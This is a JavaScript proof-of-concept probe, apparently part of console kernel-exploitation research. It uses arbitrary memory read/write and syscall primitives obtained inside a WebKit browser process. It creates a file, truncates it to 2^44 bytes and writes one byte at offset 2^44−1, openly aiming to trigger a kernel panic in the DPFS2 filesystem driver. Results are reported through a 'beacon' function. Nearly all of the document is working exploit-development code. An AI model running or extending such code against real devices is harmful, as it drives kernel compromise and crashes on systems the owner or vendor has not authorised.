// probe557 — PFS/DPFS2 P1c: pwrite at 2^44−1 (forces bmap/allocation).
//
// probe556's pread at 2^44−1 returned 1 (a zero byte from a hole) with no
// panic. A hole read may never call dpfs2_get_blkno, and/or the FS block size
// is not 4 KiB (so the tested offset did not give lbn=0xffffffff). This probe
// writes one byte at the same offset, forcing the block-allocation/bmap path.
//
// DELIBERATE PANIC TEST. Rounds 0–1 (open + truncate + lseek) beacon the size
// before the pwrite; if the pwrite panics, the console reboots and the round-2
// beacon is lost. The p3_557 file is a throwaway; unlink runs only on survival.
const P557_SYS = {
  open: 0x5,
  close: 0x6,
  unlink: 0xa,
  fstat: 0xbd,
  ftruncate: 0x1e0,
  lseek: 0x1de,
  pwrite: 0x1dc,
};
const P557_PATH_ABS = '/user/system/webkit/webbrowser/p3_557';
const P557_PATH_REL = 'user/system/webkit/webbrowser/p3_557';
const P557_OFF = 0x0fffffffffff; // 2^44 - 1

let p557_abs = 0;
let p557_rel = 0;
let p557_st = 0;
let p557_buf = 0;
let p557_fd = -1;
let p557_path = 0;
let p557_ok = 0;

function p557_str(addr, s) {
  for (let i = 0; i < s.length; i++) write8(addr + i, s.charCodeAt(i));
  write8(addr + s.length, 0);
}

function poc_prepare() {
  p557_abs = malloc(0x80);
  p557_rel = malloc(0x80);
  p557_st = malloc(0x78);
  p557_buf = malloc(8);
  p557_str(p557_abs, P557_PATH_ABS);
  p557_str(p557_rel, P557_PATH_REL);
  for (let i = 0; i < 0x78; i++) write8(p557_st + i, 0xcc);
  write8(p557_buf, 0x41);
  globalThis.POC_ROUNDS = 3;
}

function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const S = (id, args, tag) => ({ rax: id, address: t.syscall_wrapper, args, tag });
  const O_CREAT_RDWR = 0x202;
  const MODE = 0x1a4;

  if (R === 0) return [
    S(P557_SYS.open, [p557_abs, O_CREAT_RDWR, MODE], 'open_abs'),
    S(P557_SYS.open, [p557_rel, O_CREAT_RDWR, MODE], 'open_rel'),
    ER,
  ];

  if (R === 1) {
    if (p557_fd < 0) return [ER];
    return [
      S(P557_SYS.ftruncate, [p557_fd, 0x100000000000], 'ftruncate_2p44'),
      S(P557_SYS.lseek, [p557_fd, 0, 2], 'lseek_end'),
      S(P557_SYS.fstat, [p557_fd, p557_st], 'fstat'),
      ER,
    ];
  }

  if (R === 2) {
    if (p557_fd < 0 || !p557_ok) return [ER];
    return [
      S(P557_SYS.pwrite, [p557_fd, p557_buf, 1, P557_OFF], 'pwrite_edge'),
      S(P557_SYS.lseek, [p557_fd, 0, 2], 'lseek_after'),
      S(P557_SYS.fstat, [p557_fd, p557_st], 'fstat_after'),
      ER,
      S(P557_SYS.close, [p557_fd], 'close'),
      S(P557_SYS.unlink, [p557_path], 'unlink'),
    ];
  }
  return [ER];
}

function p557_num(x) {
  if (x === null || x === undefined) return -2;
  return Number(BigInt.asIntN(64, x));
}
function p557_hexnum(x) {
  const v = p557_num(x);
  if (v < 0) return String(v);
  return '0x' + v.toString(16);
}
function p557_errno(x) {
  try {
    const p = BigInt.asUintN(64, x);
    if (p < 0x800000000n || p >= 0x900000000n) return -1;
    return read_uint32(read_memory(Number(p), 4, 'p557e'), 0);
  } catch (e) {
    return -1;
  }
}

function poc_done() {
  const v = globalThis.POC_PREV;
  const R = globalThis.POC_ROUND;
  if (R === 0) {
    const a = p557_num(v[1]);
    const r = p557_num(v[2]);
    if (a >= 0) { p557_fd = a; p557_path = p557_abs; }
    else if (r >= 0) { p557_fd = r; p557_path = p557_rel; }
    else { p557_fd = -1; p557_path = 0; }
    beacon('P557O', `abs=${a}|rel=${r}|use=${p557_fd}|errno=${p557_errno(v[3])}`);
    return false;
  }
  if (R === 1) {
    if (p557_fd < 0) { beacon('P557T', 'nofd'); return false; }
    const trunc = p557_num(v[1]);
    const seek = p557_num(v[2]);
    p557_ok = trunc === 0 && seek === 0x100000000000 ? 1 : 0;
    beacon(
      'P557T',
      `trunc=${trunc}|lseek=${p557_hexnum(v[2])}|fstat=${p557_num(v[3])}` +
        `|errno=${p557_errno(v[4])}|ok=${p557_ok}`,
    );
    return false;
  }
  if (R === 2) {
    if (p557_fd < 0 || !p557_ok) { beacon('P557', 'skip'); return false; }
    beacon(
      'P557',
      `pwrite=${p557_num(v[1])}|lseek=${p557_hexnum(v[2])}|fstat=${p557_num(v[3])}` +
        `|errno=${p557_errno(v[4])}|close=${p557_num(v[5])}|unlink=${p557_num(v[6])}`,
    );
    return false;
  }
  return false;
}

function poc_finish() {}
